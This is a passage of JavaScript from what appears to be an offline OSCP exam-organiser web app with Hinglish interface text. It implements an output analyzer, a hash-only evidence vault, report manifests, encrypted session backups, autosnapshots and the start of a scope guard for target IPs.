 root.innerHTML=analyzerDetections.length?analyzerDetections.map((d,i)=>`<div class="detectCard ${d.level}"><div class="row" style="justify-content:space-between"><div><label><input class="detectSelect" data-di="${i}" type="checkbox" ${d.selected&&!d.skipApply?'checked':''} ${d.skipApply?'disabled':''}> <span class="detectTitle">${esc(d.title)}</span></label><div class="chips" style="margin-top:5px"><span class="chip">${esc(d.tag)}</span>${d.signal?`<span class="chip">signal:${esc(d.signal)}</span>`:''}<span class="chip">${esc(confLabel(d.confidence))}</span></div></div><button class="btn analyzerOpenTag" data-tag="${esc(d.tag)}">Tag kholo</button></div><div class="detectReason">${esc(d.why)}</div><div class="detectExcerpt">${esc(d.excerpt)}</div></div>`).join(''):'<div class="muted">Koi known high-signal pattern nahi mila. Iska matlab ye nahi ki output important nahi hai; full reference/search manually use karo.</div>';
 $$('.detectSelect').forEach(x=>x.onchange=()=>{analyzerDetections[+x.dataset.di].selected=x.checked;renderAnalyzer()});
 $$('.analyzerOpenTag').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.tag;switchView('searchView');renderSearch(b.dataset.tag)});
}
function renderAnalyzerTarget(){
 const s=$('#analyzerTarget');if(!s)return;s.innerHTML=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('')||'<option value="">Koi target nahi</option>';s.value=activeTargetId||targets[0]?.id||'';
}
$('#analyzeOutput').onclick=()=>{analyzerDetections=analyzeText($('#analyzerInput').value);renderAnalyzer()};
$('#clearAnalyzer').onclick=()=>{$('#analyzerInput').value='';analyzerDetections=[];renderAnalyzer()};
$('#analyzerTarget').onchange=e=>setActiveTarget(e.target.value);
$('#applyAllDetections').onclick=()=>{
 const t=targets.find(x=>x.id===$('#analyzerTarget').value)||activeTarget();if(!t){alert('Pehle target add/select karo.');return}
 const selected=analyzerDetections.filter(d=>d.selected&&!d.skipApply);let added=0;
 selected.forEach(d=>{
   if(d.signal&&!hasSignal(t,d.signal))t.signals.push(d.signal);
   if(d.status==='privesc'){t.status.privesc=true;t.stage='evidence';t.confidence='exploited'}
   if(!t.findings.some(f=>f.title===d.title)){t.findings.push({title:d.title,tag:d.tag,confidence:d.confidence,created:Date.now(),source:'output-analyzer'});added++}
 });
 if(selected.length){logEvent(t,'analysis',`Output Analyzer ne apply kiye ${selected.length} detection(s): ${selected.map(x=>x.title).join('; ')}`);saveTargets();renderWorkspace();renderAnalyzer();toast(`Apply hue ${selected.length} detection(s), ${added} nayi finding(s)`)};
};

/* Evidence Vault: metadata + hash only */
function saveVault(){safeStoreSet(STORE+'evidenceVault',JSON.stringify(evidenceVault));v9Dirty=true;renderVault();renderReportEvidenceManifest();renderSessionHealth()}
function bytes(n){if(n<1024)return n+' B';if(n<1048576)return(n/1024).toFixed(1)+' KB';return(n/1048576).toFixed(1)+' MB'}
function hex(buf){return[...new Uint8Array(buf)].map(b=>b.toString(16).padStart(2,'0')).join('')}
async function hashFile(file){return hex(await crypto.subtle.digest('SHA-256',await file.arrayBuffer()))}
async function addVaultFiles(files){
 const targetId=$('#vaultTarget').value||activeTargetId,kind=$('#vaultKind').value,note=$('#vaultNote').value.trim();
 for(const file of files){
  try{
   if(file.size>50*1024*1024){toast('Skip kiya '+file.name+' — 50 MB se zyada hai, browser me hash karne ke liye bahut bada hai');continue}
   const sha=await hashFile(file);
   const existing=evidenceVault.find(x=>x.sha256===sha&&x.targetId===targetId);
   if(existing){toast(`Pehle se registered hai: ${file.name} — registered hua ${new Date(existing.addedAt).toLocaleString()}`);document.getElementById('vault-'+existing.id)?.scrollIntoView({block:'center'});continue}
   /* #858: same name, different bytes — two exports of one name need a choice. */
   if(evidenceVault.some(x=>x.name===file.name&&x.targetId===targetId&&x.sha256!==sha))toast(`Wahi naam, alag bytes: ${file.name} — kaun sa export current hai?`);
   evidenceVault.push({id:crypto.randomUUID?crypto.randomUUID():Date.now()+'-'+Math.random(),targetId,kind,note,name:file.name,size:file.size,type:file.type||'',lastModified:file.lastModified||0,sha256:sha,addedAt:Date.now(),ipVisible:false,proofVisible:false,originalLocation:false});
   const t=targets.find(x=>x.id===targetId);if(t)logEvent(t,'evidence',`Evidence registered ho gaya: ${file.name} (${kind})`);
  }catch(e){toast(`Hash fail ho gaya: ${file.name}`)}
 }
 saveTargets();saveVault();
}
function renderVaultSelectors(){
 const opts=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');['vaultTarget'].forEach(id=>{const s=$('#'+id);if(s){s.innerHTML=opts||'<option value="">Koi target nahi</option>';s.value=activeTargetId||targets[0]?.id||''}});
}
function renderVault(){
 const body=$('#vaultBody'),stats=$('#vaultStats');if(!body||!stats)return;
 /* #533: the vault is a manifest, not a backup — say so where files are
    registered, so a restore on a new machine is never mistaken for one. */
 let warn=$('#vaultManifestWarning');
 if(!warn){
  warn=document.createElement('div');warn.id='vaultManifestWarning';warn.className='tiny';
  warn.style.cssText='margin:8px 0;padding:8px;border:1px solid var(--warn,#a80);border-radius:8px';
  warn.textContent='Sirf manifest hai — vault filename, metadata aur SHA-256 store karta hai, file bytes kabhi nahi. Registered files isi browser me rehti hain; session export/restore unhe move nahi karta. Originals sambhal ke rakho.';
  stats.before(warn);
 }
 const targetId=$('#vaultTarget')?.value||activeTargetId;const items=evidenceVault.filter(x=>!targetId||x.targetId===targetId);
 /* #859: banked rows lock their kind to the bank record. */
 let bankedNames=new Set();try{bankedNames=new Set(Object.values(safeStoredJSON(STORE+'bankChecklist',{})).filter(r=>r.screenshot&&r.submittedMatch!=='mismatch').map(r=>String(r.screenshot).toLowerCase()))}catch(_){}
 /* R2-953: rows banked without ever running the diff carry an "unverified
    diff" marker — their flags were never proven against shell output. */
 let unverifiedDiffNames=new Set();try{unverifiedDiffNames=new Set(Object.values(safeStoredJSON(STORE+'bankChecklist',{})).filter(r=>r.screenshot&&!r.submittedMatch).map(r=>String(r.screenshot).toLowerCase()))}catch(_){}
 stats.innerHTML=`<div class="health"><div class="healthBox"><div class="healthNum">${evidenceVault.length}</div><div class="tiny">kul files</div></div><div class="healthBox"><div class="healthNum">${items.length}</div><div class="tiny">selected target</div></div><div class="healthBox"><div class="healthNum">${items.filter(x=>x.kind==='local-proof'||x.kind==='proof').length}</div><div class="tiny">proof-class</div></div><div class="healthBox"><div class="healthNum">${bytes(items.reduce((n,x)=>n+x.size,0))}</div><div class="tiny">manifest total (files disk par rehti hain)</div></div></div>`;
 body.innerHTML=items.length?items.map(e=>{const locked=bankedNames.has(String(e.name||'').toLowerCase());const unverifiedDiff=unverifiedDiffNames.has(String(e.name||'').toLowerCase());return`<tr id="vault-${esc(e.id)}"><td><b>${esc(e.name)}</b><div class="tiny">${new Date(e.addedAt).toLocaleString()}</div>${unverifiedDiff?'<div class="tiny">⚠ diff nahi chala — flags unverified hain</div>':''}</td><td>${esc(targetLabel(targets.find(t=>t.id===e.targetId)))}</td><td><select class="vaultKindEdit" data-eid="${esc(e.id)}" ${locked?'disabled title="Banked hai — kind bank record se match karne ke liye locked hai"':''}>${['enumeration','foothold','local-proof','privesc','proof','pivot','report','other'].map(k=>`<option ${k===e.kind?'selected':''}>${k}</option>`).join('')}</select></td><td>${bytes(e.size)}</td><td class="hash" title="Poora SHA-256 copy karne ke liye click karo" data-hash="${e.sha256}" style="cursor:pointer">${e.sha256.slice(0,18)}…</td><td><input class="vaultFlag" data-k="ipVisible" data-eid="${esc(e.id)}" type="checkbox" aria-label="IP visible hai kis ke liye: ${esc(e.name)}" ${e.ipVisible?'checked':''}></td><td><input class="vaultFlag" data-k="proofVisible" data-eid="${esc(e.id)}" type="checkbox" aria-label="Proof visible hai kis ke liye: ${esc(e.name)}" ${e.proofVisible?'checked':''}></td><td><input class="vaultFlag" data-k="originalLocation" data-eid="${esc(e.id)}" type="checkbox" aria-label="Original location kis ke liye: ${esc(e.name)}" ${e.originalLocation?'checked':''}></td><td><input class="vaultNoteEdit" data-eid="${esc(e.id)}" value="${esc(e.note||'')}" placeholder="note"></td><td><button class="btn bad vaultDel" data-eid="${esc(e.id)}">×</button></td></tr>`}).join(''):'<tr><td colspan="10" class="muted">Is target ke liye koi evidence registered nahi hai.</td></tr>';
 $$('.hash[data-hash]').forEach(x=>x.onclick=async()=>{const ok=await copyText(x.dataset.hash);setCopyStatus(x.closest('table')||x,ok,'SHA-256 copy ho gaya','Copy blocked — hash manually select karo');toast(ok?'SHA-256 copy ho gaya':'Copy blocked — hash manually select karo')}); /* #976 */
 $$('.vaultFlag').forEach(x=>x.onchange=()=>{const e=evidenceVault.find(y=>y.id===x.dataset.eid);e[x.dataset.k]=x.checked;saveVault()});
 $$('.vaultKindEdit').forEach(x=>x.onchange=()=>{const e=evidenceVault.find(y=>y.id===x.dataset.eid);e.kind=x.value;saveVault()});
 $$('.vaultNoteEdit').forEach(x=>x.onchange=()=>{const e=evidenceVault.find(y=>y.id===x.dataset.eid);e.note=x.value;saveVault()});
 $$('.vaultDel').forEach(x=>x.onclick=()=>{if(confirm('Ye manifest entry remove karun? Disk par original file ko haath nahi lagega.')){evidenceVault=evidenceVault.filter(y=>y.id!==x.dataset.eid);saveVault()}});
}
$('#vaultTarget').onchange=()=>renderVault();
$('#vaultFiles').onchange=e=>addVaultFiles([...e.target.files]);
const vaultDrop=$('#vaultDrop');['dragenter','dragover'].forEach(ev=>vaultDrop.addEventListener(ev,e=>{e.preventDefault();vaultDrop.classList.add('drag')}));['dragleave','drop'].forEach(ev=>vaultDrop.addEventListener(ev,e=>{e.preventDefault();vaultDrop.classList.remove('drag')}));vaultDrop.addEventListener('drop',e=>addVaultFiles([...e.dataTransfer.files]));
function vaultManifestMarkdown(targetId=''){
 const items=evidenceVault.filter(x=>!targetId||x.targetId===targetId);
 let bank={};try{bank=safeStoredJSON(STORE+'bankChecklist',{})}catch(_){}
 const bankByShot={};for(const r of Object.values(bank))if(r.screenshot)bankByShot[String(r.screenshot).toLowerCase()]=r;
 const bankBySha={};for(const r of Object.values(bank))if(r.vaultSha256)bankBySha[String(r.vaultSha256).toLowerCase()]=r; /* #911: match by hash when the file was renamed after banking */
 return `# OSCP Evidence Manifest\n\nGenerated: ${new Date().toISOString()}\n\n`+items.map(e=>{const byName=bankByShot[String(e.name||'').toLowerCase()],b=byName||bankBySha[String(e.sha256||'').toLowerCase()],bySha=!byName&&!!b;const banked=b&&b.submittedMatch!=='mismatch';/* R2-859: flag a vault kind that disagrees with the bank flag type. The mapping is conservative — only the two exact pairs are checked (local/ad-local → local-proof, proof/ad-proof → proof); ad-dc has no vault kind and is never flagged. */const kindForFlag={'local':'local-proof','ad-local':'local-proof','proof':'proof','ad-proof':'proof'};const expectKind=b?kindForFlag[b.flagType]:null;const kindMismatch=banked&&expectKind&&e.kind!==expectKind;const diffNote=banked&&!b.submittedMatch?' (diff not run — flags unverified)':'';return `## ${e.name}\n- Target: ${targetLabel(targets.find(t=>t.id===e.targetId))}\n- Kind: ${e.kind}\n- Size: ${e.size} bytes\n- SHA-256: \`${e.sha256}\`\n- IP visible confirmed: ${e.ipVisible?'yes':'no'}\n- Proof visible confirmed: ${e.proofVisible?'yes':'no'}\n- Original-location context confirmed: ${e.originalLocation?'yes':'no'}\n- Banked as: ${banked?(b.flagType||'unknown')+' — '+(b.points??0)+' pt'+((b.points??0)===1?'':'s')+(bySha?' (renamed since banking — was '+b.screenshot+')':'')+diffNote:(b?'MISMATCH — re-verify (submitted value did not match shell output)':'not banked')}${kindMismatch?'\n- Kind check: ⚠ MISMATCH — vault kind \''+e.kind+'\' but banked as \''+b.flagType+'\' — re-check before submitting':''}\n- Note: ${e.note||''}\n`}).join('\n');
}
$('#exportVaultManifest').onclick=()=>downloadText('OSCP-evidence-manifest.md',vaultManifestMarkdown(),'text/markdown');

function reportEvidenceHTML(t){
 const items=evidenceVault.filter(e=>e.targetId===t?.id);if(!items.length)return'<div class="muted">Is target ke liye koi evidence file registered nahi hai.</div>';
 return items.map(e=>`<div class="favorite"><div><b>${esc(e.name)}</b><div class="tiny">${esc(e.kind)} · SHA-256 ${esc(e.sha256.slice(0,16))}…</div></div><div>${e.ipVisible?'<span class="evidenceBadge ok">IP ✓</span>':'<span class="evidenceBadge miss">IP ?</span>'} ${e.proofVisible?'<span class="evidenceBadge ok">proof ✓</span>':'<span class="evidenceBadge miss">proof ?</span>'}</div></div>`).join('');
}
function renderReportEvidenceManifest(){const root=$('#reportEvidenceManifest'),t=activeTarget();if(root)root.innerHTML=reportEvidenceHTML(t)}
const v9ReportMarkdownBase=reportMarkdown;
reportMarkdown=function(t){
 const base=v9ReportMarkdownBase(t),items=evidenceVault.filter(e=>e.targetId===t.id);
 if(!items.length)return base;
 return base+`\n\n## Evidence File Manifest\n\n${items.map(e=>`- **${e.name}** — ${e.kind} — SHA-256 \`${e.sha256}\` — IP visible: ${e.ipVisible?'yes':'no'} — proof visible: ${e.proofVisible?'yes':'no'} — note: ${e.note||''}`).join('\n')}\n`;
}
const v9RenderReportBase=renderReport;
renderReport=function(){v9RenderReportBase();renderReportEvidenceManifest()};

/* Session payload extension + restore */
const v9SessionPayloadBase=sessionPayload;
sessionPayload=function(includeSecrets=false){
 boardConfig={...boardConfig};const o=v9SessionPayloadBase(includeSecrets);o.app='OSCP-V9';o.version=9;o.boardConfig=boardConfig;o.evidenceVault=evidenceVault;return o;
}
function clearSessionSecretsForRestore(){sessionSecrets={};sessionCredentialSecrets={};sessionOnlyTargetIds.clear();sessionOnlyCredIds.clear()}
function restoreV9Payload(o){
 if(!o||!Array.isArray(o.targets))throw new Error('targets missing hain');
 targets=o.targets.map(t=>upgradeV8Target(upgradeTarget(t)));
 credentials=Array.isArray(o.credentials)?o.credentials.map(c=>({...c,checks:c.checks||{}})):[];
 favorites=Array.isArray(o.favorites)?o.favorites:[];
 evidenceVault=Array.isArray(o.evidenceVault)?o.evidenceVault:[];
 boardConfig=o.boardConfig||{rawPlanningTarget:null};
 settings={...defaultSettings,...(o.settings||{}),PASSWORD:o.settings?.PASSWORD||''};safeStoreSet(STORE+'settings',JSON.stringify(settings));
 preflightData=o.preflight||null;
 activeTargetId=o.activeTargetId&&targets.some(t=>t.id===o.activeTargetId)?o.activeTargetId:(targets[0]?.id||'');
 // A restore is a state replacement, not a merge. Clear session-only secret maps first
 // so secret-free snapshots/imports cannot inherit stale credentials from old IDs.
 clearSessionSecretsForRestore();
 /* #1000: a successful restore must delete what the payload does not carry
   (timers, strategy progress, rule lock, nav) — else restore is a merge. */
 const nonPayloadKeys=['stuckTimer','evidenceTimer','evidenceTimerLog','windowsStrategy','adFastPath','adEdgePlanner','credentialRoute','rubeusRoute','accessLadder','linuxStrategy','adWinningSteps','examRuleLock','view_scrolls','last_view','guardConfig','expertPrefs','freshness','preExam','autosnapshots'];
 /* 'settings' is NOT in this list: it is written from the payload/defaults
    two statements above, and verifyPersistence requires the key whenever
    the live settings are non-empty — deleting it made every restore fail
    verification ("persistence verification failed for settings") and the
    rollback fail too (import-safety browser smoke, file mode). */
 for(const k of nonPayloadKeys)safeStoreRemove(STORE+k);
 try{if(window.OSCP_STUCK_RESET?.reset)window.OSCP_STUCK_RESET.reset()}catch(e){}
 timer.running=false;clearInterval(timer.tick);timer.tick=null;timer.elapsed=0;timer.started=0;timer.limitFired=false;
 /* #513/#526/#527: payload-carried state is restored, not cleared. */
 if(o.lastExamStart)safeStoreSet(STORE+'lastExamStart',JSON.stringify(o.lastExamStart));else safeStoreRemove(STORE+'lastExamStart');
 if(o.credTested&&typeof o.credTested==='object')safeStoreSet(STORE+'credTested',JSON.stringify(o.credTested));else safeStoreRemove(STORE+'credTested');
 if(o.bankChecklist&&typeof o.bankChecklist==='object')safeStoreSet(STORE+'bankChecklist',JSON.stringify(o.bankChecklist));else safeStoreRemove(STORE+'bankChecklist');
 if(Array.isArray(o.stuckLog))safeStoreSet(STORE+'stuckLog',JSON.stringify(o.stuckLog));else safeStoreRemove(STORE+'stuckLog');
 /* #514: `oscp:` keys the payload does not carry are deleted (tab-claim
   excluded — live multi-tab coordination, not user state). */
 if(o.oscpColon&&typeof o.oscpColon==='object'){
  try{
   for(let i=localStorage.length-1;i>=0;i--){const k=localStorage.key(i);if(k&&k.startsWith('oscp:')&&k!=='oscp:tab-claim:v34'&&!(k in o.oscpColon))safeStoreRemove(k)}
   for(const [k,v] of Object.entries(o.oscpColon))safeStoreSet(k,String(v));
  }catch(e){}
 }
 updateTimer();
 targets.forEach(t=>{if(t.creds)sessionSecrets[t.id]=t.creds;if(!persistSecrets)t.creds=''});
 credentials.forEach(c=>{if(c.secret)sessionCredentialSecrets[c.id]=c.secret;if(!persistSecrets)c.secret=''});
 safeStoreSet(STORE+'boardConfig',JSON.stringify(boardConfig));
 saveTargets();saveOps();saveVault();renderSettings();renderPlaceholders();prepareCode();renderAllV9();
}
/* Normal session import is validated before mutation and restored through the current restore chain. */

/* AES-GCM encrypted backups */
function b64(bytes){let s='';for(const b of bytes)s+=String.fromCharCode(b);return btoa(s)}
function unb64(s){const raw=atob(s);return Uint8Array.from(raw,c=>c.charCodeAt(0))}
const MAX_IMPORT_FILE_BYTES=50_000_000;
const MAX_TEXT_INTAKE_CHARS=10_000_000;
const MAX_ENCRYPTED_PAYLOAD_BYTES=40_000_000;
function assertImportFileSize(file,label='backup'){
 if(!file||!Number.isFinite(+file.size))return true;
 if(+file.size>MAX_IMPORT_FILE_BYTES)throw new Error(`${label} bahut bada hai (${Math.ceil(+file.size/1_000_000)} MB). ${MAX_IMPORT_FILE_BYTES/1_000_000} MB se badi files refuse karo taaki ye offline console safe rahe.`);
 return true;
}
function decodeBackupB64(value,label,exactLength=0,maxLength=MAX_ENCRYPTED_PAYLOAD_BYTES){
 if(typeof value!=='string'||!value.length)throw new Error(`${label} missing hai`);
 if(value.length>Math.ceil(maxLength*4/3)+8)throw new Error(`${label} bahut bada hai`);
 if(value.length%4!==0||!/^[A-Za-z0-9+/]*={0,2}$/.test(value))throw new Error(`${label} valid base64 nahi hai`);
 let bytes;try{bytes=unb64(value)}catch(_){throw new Error(`${label} valid base64 nahi hai`)}
 if(exactLength&&bytes.length!==exactLength)throw new Error(`${label} decode hokar ${exactLength} bytes hona chahiye`);
 if(bytes.length>maxLength)throw new Error(`${label} safe size limit se zyada hai`);
 return bytes;
}
function validateEncryptedContainer(container){
 if(!container||typeof container!=='object'||Array.isArray(container))throw new Error('Encrypted backup container ek object hona chahiye');
 if(container.format!=='OSCP-V10-AESGCM')throw new Error('Unsupported OSCP encrypted backup format hai');
 if(container.kdf!==undefined&&container.kdf!=='PBKDF2-SHA256')throw new Error('Unsupported encrypted-backup KDF hai');
 if(container.version!==undefined&&+container.version!==1)throw new Error('Unsupported encrypted-backup container version hai');
 const iterations=Number(container.iterations);if(!Number.isInteger(iterations)||iterations<100_000||iterations>1_000_000)throw new Error('Encrypted-backup PBKDF2 iterations 100000 aur 1000000 ke beech hone chahiye');
 const salt=decodeBackupB64(container.salt,'Encrypted-backup salt',16,16),iv=decodeBackupB64(container.iv,'Encrypted-backup IV',12,12),cipher=decodeBackupB64(container.ciphertext,'Encrypted-backup ciphertext',0,MAX_ENCRYPTED_PAYLOAD_BYTES);
 if(cipher.length<16)throw new Error('Encrypted-backup ciphertext bahut chhota hai');
 return{iterations,salt,iv,cipher};
}
function requireBackupCrypto(){if(!globalThis.crypto?.subtle||typeof crypto.getRandomValues!=='function')throw new Error('Encrypted backups ke liye Web Crypto chahiye. Is offline file ko aise modern browser context me kholo jo Web Crypto support karta ho.');return true}
async function deriveBackupKey(pass,salt,iterations=250000){
 requireBackupCrypto();const material=await crypto.subtle.importKey('raw',new TextEncoder().encode(pass),'PBKDF2',false,['deriveKey']);
 return crypto.subtle.deriveKey({name:'PBKDF2',salt,iterations,hash:'SHA-256'},material,{name:'AES-GCM',length:256},false,['encrypt','decrypt']);
}
async function encryptPayload(obj,pass){
 requireBackupCrypto();const salt=crypto.getRandomValues(new Uint8Array(16)),iv=crypto.getRandomValues(new Uint8Array(12)),iterations=250000,key=await deriveBackupKey(pass,salt,iterations);
 const clear=new TextEncoder().encode(JSON.stringify(obj));if(clear.length>MAX_ENCRYPTED_PAYLOAD_BYTES)throw new Error('Session safe encrypted browser backup ke liye bahut bada hai');
 const cipher=new Uint8Array(await crypto.subtle.encrypt({name:'AES-GCM',iv},key,clear));
 return {format:'OSCP-V10-AESGCM',version:1,kdf:'PBKDF2-SHA256',iterations,salt:b64(salt),iv:b64(iv),ciphertext:b64(cipher),created:new Date().toISOString()};
}
async function decryptPayload(container,pass){
 const checked=validateEncryptedContainer(container),key=await deriveBackupKey(pass,checked.salt,checked.iterations);
 const clear=await crypto.subtle.decrypt({name:'AES-GCM',iv:checked.iv},key,checked.cipher);
 if(clear.byteLength>MAX_ENCRYPTED_PAYLOAD_BYTES)throw new Error('Decrypted backup safe size limit se zyada hai');
 return JSON.parse(new TextDecoder().decode(clear));
}
$('#exportEncrypted').onclick=async()=>{
 const pass=$('#encPassphrase').value;if(pass.length<8){alert('Kam se kam 8 characters ka passphrase use karo.');return}
 try{const obj=await encryptPayload(sessionPayload($('#encIncludeSecrets').checked),pass);downloadText('oscp-encrypted-backup.json',JSON.stringify(obj,null,2),'application/json');markExternalBackup('encrypted session');toast('Encrypted backup export ho gaya')}catch(e){alert('Encryption fail ho gaya: '+e.message)}
};

/* Secret-free autosnapshots */
function snapshotPayload(){
 const o=sessionPayload(false);o.preflight=null;return o;
}
function snapshotNow(reason='manual'){
 try{
  const snap={id:Date.now()+'-'+Math.random().toString(16).slice(2),at:Date.now(),reason,kind:/^before/.test(String(reason||''))?'safety':'routine',payload:snapshotPayload()};
  const isPre=s=>/^before/.test(String(s?.reason||''));
  const dropOldest=n=>{let i=n.length-1;for(let j=n.length-1;j>=0;j--){if(!isPre(n[j])){i=j;break}}return n.splice(i,1)[0]};
  let next=[snap,...autosnapshots];const dropped=[];
  while(next.length>8)dropped.push(dropOldest(next));
  let saved=false;while(next.length&&!saved){saved=safeStoreSet(STORE+'autosnapshots',JSON.stringify(next));if(!saved)dropped.push(dropOldest(next))}if(!saved)throw new Error('storage write fail ho gaya');autosnapshots=next;lastSnapshotAt=snap.at;safeStoreSet(STORE+'lastSnapshotAt',String(lastSnapshotAt));v9Dirty=false;renderSnapshots();renderCockpitRecovery();if(dropped.length)toast('Restore point save ho gaya; sabse purana snapshot hata diya'+(dropped.length===1?'':'s')+': '+dropped.map(s=>s.reason+' @ '+new Date(s.at).toLocaleTimeString()).join('; '));return snap;
 }catch(e){toast('Autosnapshot fail ho gaya — browser storage full ho sakta hai');return false}
}
function renderSnapshots(){
 const root=$('#snapshotList');if(!root)return;root.innerHTML=autosnapshots.length?autosnapshots.map(s=>`<div class="snapshot"><div class="row" style="justify-content:space-between"><div><div class="snapshotTitle">${new Date(s.at).toLocaleString()}</div><div class="snapshotMeta">${esc(s.reason)} · ${(s.payload.targets||[]).length} targets · ${(s.payload.credentials||[]).length} credentials · dedicated secrets excluded hain</div></div><div><button class="btn snapRestore" data-sid="${esc(s.id)}">Restore karo</button><button class="btn bad snapDelete" data-sid="${esc(s.id)}" title="Recovery snapshot delete karo">Delete karo</button></div></div></div>`).join(''):'<div class="muted">Abhi koi autosnapshot nahi hai.</div>';
 $$('.snapRestore').forEach(b=>b.onclick=()=>{const s=autosnapshots.find(x=>x.id===b.dataset.sid);if(s&&confirm('Ye secret-field-free snapshot restore karun? Current state replace ho jayega.')){try{const pre=snapshotNow('snapshot restore se pehle');if(pre===false){alert('Tumhara current state save nahi ho saka — restore rok diya, kuch change nahi hua.');return}assertRestorableBackup(s.payload);restoreV9Payload(s.payload);toast('Snapshot restore ho gaya')}catch(err){alert('Snapshot kharab hai — restore blocked: '+err.message)}}});
 $$('.snapDelete').forEach(b=>b.onclick=()=>{const s=autosnapshots.find(x=>x.id===b.dataset.sid);if(!s||!confirm('Ye recovery snapshot delete karun? Ye undo nahi ho sakta.'))return;autosnapshots=autosnapshots.filter(x=>x.id!==b.dataset.sid);safeStoreSet(STORE+'autosnapshots',JSON.stringify(autosnapshots));renderSnapshots();renderCockpitRecovery()});
}
function renderCockpitRecovery(){const r=$('#cockpitRecovery');if(!r)return;r.innerHTML=lastSnapshotAt?`Aakhri secret-field-free restore point: <b>${new Date(lastSnapshotAt).toLocaleString()}</b><br><span class="tiny">${autosnapshots.length} restore point(s) rakhe hain.</span>`:'Abhi koi restore point nahi bana.'}
$('#manualSnapshot').onclick=()=>{snapshotNow('manual');toast('Restore point ban gaya')};
$('#cockpitSnapshotNow').onclick=()=>{snapshotNow('cockpit');toast('Restore point ban gaya')};

/* Mark dirty when V9 state changes without snapshotting every keystroke. */
const v9SaveTargetsBase=saveTargets;
saveTargets=function(){v9SaveTargetsBase();v9Dirty=true};
const v9SaveOpsBase=saveOps;
saveOps=function(){v9SaveOpsBase();v9Dirty=true};

setInterval(()=>{if(v9Dirty&&Date.now()-lastSnapshotAt>5*60*1000)snapshotNow('5-minute autosave')},60*1000);
document.addEventListener('visibilitychange',()=>{if(document.visibilityState==='hidden'&&v9Dirty&&Date.now()-lastSnapshotAt>2*60*1000)snapshotNow('page hidden hua')});
window.addEventListener('beforeunload',()=>{if(v9Dirty&&Date.now()-lastSnapshotAt>2*60*1000)snapshotNow('unload se pehle')});

/* Session health */
function sessionHealthData(){
 const ids=new Set(targets.map(t=>t.id)),dupeTargets=targets.length-ids.size,orphCred=credentials.filter(c=>c.sourceTarget&&!ids.has(c.sourceTarget)).length,orphEv=evidenceVault.filter(e=>e.targetId&&!ids.has(e.targetId)).length,noIp=targets.filter(t=>!t.ip).length;
 return {dupeTargets,orphCred,orphEv,noIp};
}
function renderSessionHealth(){
 const root=$('#sessionHealth');if(!root)return;const h=sessionHealthData(),issues=h.dupeTargets+h.orphCred+h.orphEv+h.noIp;
 root.innerHTML=`<div class="healthBox"><div class="healthNum">${targets.length}</div><div class="tiny">targets</div></div><div class="healthBox"><div class="healthNum">${credentials.length}</div><div class="tiny">credential records</div></div><div class="healthBox"><div class="healthNum">${evidenceVault.length}</div><div class="tiny">evidence manifest entries</div></div><div class="healthBox"><div class="healthNum">${issues}</div><div class="tiny">data-health issue(s)</div></div>`;
 if(issues)root.innerHTML+=`<div class="opsSpan12 muted">Issues: duplicate target IDs ${h.dupeTargets}; orphan credentials ${h.orphCred}; orphan evidence ${h.orphEv}; bina IP wale targets ${h.noIp}.</div>`;
}

/* R2 #476 (3 Dec 2026): the v8 → v9 legacy migration block was deleted —
   state-migration.js runs first and already migrates v8 state to v16. */

function renderAllV9(){
 renderAllV8();renderAnalyzerTarget();renderAnalyzer();renderVaultSelectors();renderVault();renderReportEvidenceManifest();renderSnapshots();renderCockpitRecovery();renderSessionHealth();
}
const v9SwitchView=switchView;
switchView=function(id){v9SwitchView(id);if(id==='analyzerView'){renderAnalyzerTarget();renderAnalyzer()}if(id==='vaultView'){renderVaultSelectors();renderVault()}if(id==='sessionView'){renderSnapshots();renderSessionHealth()}};

/* ===== V10 Scope Guard / Command Journal ===== */
window.__OSCP_CORE_STAGE__='v10';
let guardConfig=safeStoredRecord(STORE+'guardConfig',{entries:[],requireScope:true,checkPlaceholders:true,lhost:'',msfTargetId:''});
function normalizeGuardConfig(v){v=plainRecord(v)?v:{};return{entries:Array.isArray(v.entries)?v.entries.map(x=>String(x??'').trim()).filter(Boolean):[],requireScope:v.requireScope!==false,checkPlaceholders:v.checkPlaceholders!==false,lhost:typeof v.lhost==='string'?v.lhost:'',msfTargetId:typeof v.msfTargetId==='string'?v.msfTargetId:''}}
guardConfig=normalizeGuardConfig(guardConfig);
let journalPreview=[];const RULE_VERIFIED_DATE='2026-09-23';
function upgradeV10Target(t){t=upgradeV8Target(upgradeTarget(t));t.journal=Array.isArray(t.journal)?t.journal:[];return t}targets=targets.map(upgradeV10Target);const v10NewTargetBase=newTarget;newTarget=function(){return upgradeV10Target(v10NewTargetBase())};

/* R2 #476 (3 Dec 2026): the v9 → v10 legacy migration block was deleted —
   state-migration.js runs first and already migrates v9 state to v16. */

function parseIPv4(s){const a=s.split('.').map(Number);return a.length===4&&a.every(x=>Number.isInteger(x)&&x>=0&&x<=255)?a:null}function ipToInt(ip){const a=parseIPv4(ip);if(!a)return null;return (((a[0]<<24)>>>0)+(a[1]<<16)+(a[2]<<8)+a[3])>>>0}function ipInCidr(ip,cidr){const [base,bitsRaw]=cidr.split('/'),bits=+bitsRaw;if(!parseIPv4(ip)||!parseIPv4(base)||!Number.isInteger(bits)||bits<0||bits>32)return false;const mask=bits===0?0:(0xffffffff<<(32-bits))>>>0;return((ipToInt(ip)&mask)>>>0)===((ipToInt(base)&mask)>>>0)}
function normalizeScopeEntry(x){return String(x??'').trim().toLowerCase()}
function normalizedScope(){return(Array.isArray(guardConfig?.entries)?guardConfig.entries:[]).map(normalizeScopeEntry).filter(Boolean)}
function scopeEntryMatches(host){host=(host||'').replace(/^\[|\]$/g,'').toLowerCase();if(!host)return true;return normalizedScope().some(e=>{const x=e.toLowerCase();if(x.includes('/')&&parseIPv4(host))return ipInCidr(host,x);if(x===host)return true;if(x.startsWith('*.')&&host.endsWith(x.slice(1)))return true;return false})}
function isLocalCommandAddress(host){host=String(host||'').replace(/^\[|\]$/g,'').toLowerCase();if(!host)return false;if(['0.0.0.0','::','::1','localhost','240.0.0.1'].includes(host))return true;const ip=parseIPv4(host);return !!(ip&&ip[0]===127)}
function hostInScope(host){host=(host||'').replace(/^\[|\]$/g,'').toLowerCase();if(!host||scopeEntryMatches(host))return true;const alias=targets.find(t=>String(t?.host||'').trim().toLowerCase()===host);return !!(alias?.ip&&scopeEntryMatches(String(alias.ip).trim()))}
